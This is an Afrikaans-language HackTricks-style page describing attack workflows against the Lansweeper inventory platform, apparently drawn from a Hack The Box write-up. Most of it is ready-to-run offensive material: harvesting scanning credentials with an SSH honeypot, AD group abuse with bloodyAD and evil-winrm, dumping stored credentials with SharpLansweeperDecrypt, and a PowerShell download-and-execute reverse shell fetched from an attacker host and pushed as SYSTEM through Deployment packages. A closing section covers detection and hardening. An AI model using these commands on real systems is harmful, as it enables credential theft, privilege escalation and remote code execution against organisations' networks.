# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Misbruik van Lansweeper: insameling van aanmeldbewyse, dekripsie van geheime en RCE via ontplooiing

{{#include ../../banners/hacktricks-training.md}}

Lansweeper is ’n IT-bate-ontdekkings- en voorraadplatform wat algemeen op Windows ontplooi word en met Active Directory geïntegreer is. Aanmeldbewyse wat in Lansweeper opgestel is, word deur sy skandeerenjins gebruik om oor protokolle soos SSH, SMB/WMI en WinRM by bates aan te meld. Verkeerde konfigurasies maak dikwels die volgende moontlik:

- Onderskepping van aanmeldbewyse deur ’n skandeerteiken na ’n gasheer onder die aanvaller se beheer (’n heuningpot) te herlei
- Misbruik van AD-ACL’s wat deur Lansweeper-verwante groepe blootgelê word om afstandtoegang te verkry
- Dekripsie op die gasheer van geheime wat in Lansweeper opgestel is (verbindingsstringe en gestoorde skandeer-aanmeldbewyse)
- Kode-uitvoering op bestuurde eindpunte via die Deployment-funksie (wat dikwels as SYSTEM loop)

Hierdie bladsy som praktiese aanvallerwerkvloeie en opdragte op om hierdie gedrag tydens aanvalsimulasies uit te buit.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Versamel skandeer-aanmeldbewyse via ’n heuningpot (SSH-voorbeeld)

Idee: skep ’n Scanning Target wat na jou gasheer wys en koppel bestaande Scanning Credentials daaraan. Wanneer die skandering loop, sal Lansweeper probeer om met daardie aanmeldbewyse te verifieer, en jou heuningpot sal dit vasvang.<sup>[[1]](#references)</sup>

Stappe-oorsig (webkoppelvlak):
- Skandering → Skanderingsteikens → Voeg skanderingsteiken by
  - Tipe: IP Range (of Single IP) = jou VPN-IP
  - Stel die SSH-poort op iets wat bereikbaar is (bv. 2022 as 22 geblokkeer is)
  - Deaktiveer die skedule en beplan om dit handmatig te begin
- Scanning → Scanning Credentials → maak seker dat Linux/SSH-aanmeldbewyse bestaan; koppel hulle aan die nuwe teiken (aktiveer almal indien nodig)
- Klik “Scan now” op die teiken
- Laat ’n SSH-heuningpot loop en haal die gepoogde gebruikernaam/wagwoord uit

Voorbeeld met sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Valideer die vasgevangde aanmeldbewyse teen DC-dienste:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Notas
- Ander protokolle is nie dieselfde nie: ’n SMB/WinRM-luisteraar ontvang gewoonlik ’n NTLM-uitdaging-en-antwoord eerder as ’n gewone tekswagwoord. Om dit te kraak of oor te dra, hang af van die onderhandelde protokolbeskermings; sien [netwerkvergiftiging en aflosaanvalle](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). SSH-wagwoordverifikasie is gewoonlik die eenvoudigste geval met gewone teks.
- SSH-verifikasie met ’n publieke sleutel stel die gebruikersnaam en die publieke sleutel se vingerafdruk aan die bediener bloot, **nie** die private sleutel of sy wagwoordfrase nie. Herwin aanmeldbewyse wat op sleutels berus vanaf die gekompromitteerde Lansweeper-bediener, eerder as om te verwag dat ’n heuningpot dit sal openbaar.<sup>[[2]](#references)</sup>
- Baie skandeerders identifiseer hulself met kenmerkende kliëntbaniere (bv. RebexSSH) en sal onskadelike opdragte probeer uitvoer (uname, whoami, ens.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>Die volgorde waarin geloofsbriewe gekies word, maak saak

Wanneer daar weer geskandeer word, probeer Lansweeper eers weer die geloofsbrief wat laas vir daardie bate gewerk het, dan die uitdruklik gekoppelde geloofsbriewe in hul opgestelde volgorde, en laastens die globale geloofsbrief van dieselfde tipe. ’n Heuningpot wat die eerste wagwoordverifikasie aanvaar, sal dus gewoonlik nie latere terugvalgeloofsbriewe waarneem nie; teken pogings aan en wys hulle af tydens ’n gemagtigde assessering van die geloofspad, indien die doel is om die volledige terugvalvolgorde te verifieer.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Misbruik van AD-ACL’s: verkry afstandstoegang deur jouself by ’n programadministrateursgroep te voeg

Gebruik BloodHound om die effektiewe regte van die gekompromitteerde rekening op te som. ’n Algemene bevinding is ’n skandeerder- of programspesifieke groep (bv. “Lansweeper Discovery”) met GenericAll-regte oor ’n bevoorregte groep (bv. “Lansweeper Admins”). As die bevoorregte groep ook ’n lid van “Remote Management Users” is, word WinRM beskikbaar sodra ons onsself byvoeg.<sup>[[1]](#references)[[5]](#references)</sup>

Voorbeelde van versameling:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Misbruik GenericAll op ’n groep met BloodyAD (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Kry dan ’n interaktiewe dop:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Wenk: Kerberos-bewerkings is tydsensitief. As jy KRB_AP_ERR_SKEW teëkom, sinkroniseer eers met die DC:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Dekripteer Lansweeper-gekonfigureerde geheime op die gasheer

Op die Lansweeper-bediener stoor die ASP.NET-werf gewoonlik ’n geënkripteerde verbindingstring en ’n simmetriese sleutel wat deur die toepassing gebruik word. Met gepaste plaaslike toegang kan jy die databasisverbindingstring dekripteer en dan die gestoorde skanderinggeloofsbriewe onttrek.<sup>[[1]](#references)</sup>

Tipiese liggings:
- Webkonfigurasie: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Toepassingsleutel: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Gebruik SharpLansweeperDecrypt om dekripsie en die storting van gestoorde geloofsbriewe te outomatiseer. Sonder argumente dekripteer die huidige uitvoerbare lêer `web.config`, koppel aan die databasis en stort alle gekonfigureerde skanderinggeloofsbriewe; `-e` ondersteun ook vanlyn/handmatige dekripsie wanneer ’n geënkripteerde waarde en die sleutellêer reeds beskikbaar is:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Die verwagte uitvoer sluit databasisverbindingbesonderhede en ongeënkripteerde skanderinggeloofsbriewe in, soos Windows- en Linux-rekeninge wat in die hele omgewing gebruik word. Hierdie rekeninge het dikwels verhoogde plaaslike regte op domeingashere:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Gebruik herwonne Windows-skanderinggeloofsbriewe vir bevoorregte toegang:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Lansweeper-ontplooiing → RCE as SYSTEM

As lid van “Lansweeper Admins” stel die webkoppelvlak Ontplooiing en Konfigurasie beskikbaar. Onder Deployment → Deployment packages kan jy pakkette skep wat arbitrêre opdragte op geteikende bates uitvoer. Lansweeper gebruik ’n administratiewe skanderingseintekenbewys om toegang tot die teiken se Taakskeduleerder en `C$` te kry, en skep dan ’n taak vir die ontplooiing. Wanneer die pakket die **System Account** -uitvoermodus gebruik, word die loonvrag as `NT AUTHORITY\SYSTEM` uitgevoer; ander uitvoermodusse kan die gekarteerde skanderingseintekenbewys of die gebruiker wat tans aangemeld is, gebruik, verifieer dus die gekose modus eerder as om SYSTEM te aanvaar.<sup>[[1]](#references)[[7]](#references)</sup>

Stappe op hoë vlak:
- Skep ’n nuwe Deployment-pakket wat ’n PowerShell- of cmd-eenreël-opdrag uitvoer (omgekeerde dop, voeg gebruiker by, ens.).
- Kies die gewenste bate as teiken (bv. die DC/gasheer waarop Lansweeper loop) en klik Deploy/Run now.
- Kry jou dop as SYSTEM.

Voorbeeldloonvragte (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Ontplooiingsaksies is opvallend en laat logboeke in Lansweeper en Windows-gebeurtenislogboeke agter. Gebruik dit oordeelkundig.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Ontplooiingsartefakte en ’n tweede punt waar aanmeldbewyse blootgestel kan word

Die skandeerder skryf sy ontplooiingsuitvoerbare lêer onder `C:\Windows\LSDeployment` via `C$`. Pakketlêers word gewoonlik gelees vanaf `DefaultPackageShare$`, gerugsteun deur `C:\Program Files (x86)\Lansweeper\PackageShare`, of vanaf ’n pakketdeling wat spesifiek vir ’n IP-reeks is. Belangrik is dat Lansweeper dokumenteer dat die aanmeldbewys vir die pakketdeling **in omkeerbaar geënkripteerde vorm in die register van elke rekenaar wat ’n ontplooiing ontvang, gestoor word**. Beskou ’n gekompromitteerde bestuurde eindpunt as ’n moontlike plek waar die rekening vir daardie deling blootgelê kan word, en ondersoek die ontplooiingsgids, die taakskeduleerdergeskiedenis en die opgestelde pakketdelings wanneer Lansweeper-aktiwiteit gerekonstrueer word.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Opsporing en beveiliging

- Beperk of verwyder anonieme SMB-opnoemings. Monitor vir RID-siklusse en abnormale toegang tot Lansweeper-delings.
- Uitgaande verkeerbeheer: blokkeer of beperk uitgaande SSH/SMB/WinRM streng vanaf skandeerdergasheerrekenaars. Stel waarskuwings in vir nie-standaardpoorte (bv. 2022) en ongewone kliëntbaniere soos Rebex.
- Beskerm `Website\\web.config` en `Key\\Encryption.txt`. Skuif geheime na ’n kluis en roteer dit wanneer dit blootgestel word. Oorweeg diensrekeninge met minimale voorregte en gMSA waar dit haalbaar is.
- AD-monitering: stel waarskuwings in vir veranderinge aan Lansweeper-verwante groepe (bv. “Lansweeper Admins”, “Remote Management Users”) en vir ACL-veranderinge wat GenericAll-/Write-lidmaatskap op bevoorregte groepe verleen.
- Oudit die skepping/verandering/uitvoering van Deployment-pakkette en koppel nuwe afgeleë geskeduleerde take aan skryfbewerkings na `C:\Windows\LSDeployment`; stel waarskuwings in vir pakkette wat `cmd.exe`/`powershell.exe` laat loop of onverwagte uitgaande verbindings maak.
- Gee pakketdelingsaanmeldbewyse slegs **Lees en uitvoer** -toestemming en moet dit nooit vir administrasie hergebruik nie. Verkies waar prakties agentgebaseerde inventarisering: as alle rekenaars deur ’n agent geskandeer word en die ontplooiingsmodule nie gebruik word nie, vereis Lansweeper nie gestoorde skanderingseintekenbewyse vir rekenaars nie.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Verwante onderwerpe
- [SMB/LSA/SAMR-enumerasie en RID-siklusse](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Kerberos-verifikasie en oorwegings oor klokafwyking](kerberos-authentication.md)
- [BloodHound-padontleding](bloodhound.md)
- [WinRM-gebruik en laterale beweging](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Verwysings
- [1] [HTB: Sweep — Misbruik van Lansweeper-skandering, AD-ACL’s en geheime om ’n DC oor te neem (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (SSH-heuningpot)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Skep en karteer skanderingbewyse — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Ontplooiingsvereistes — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
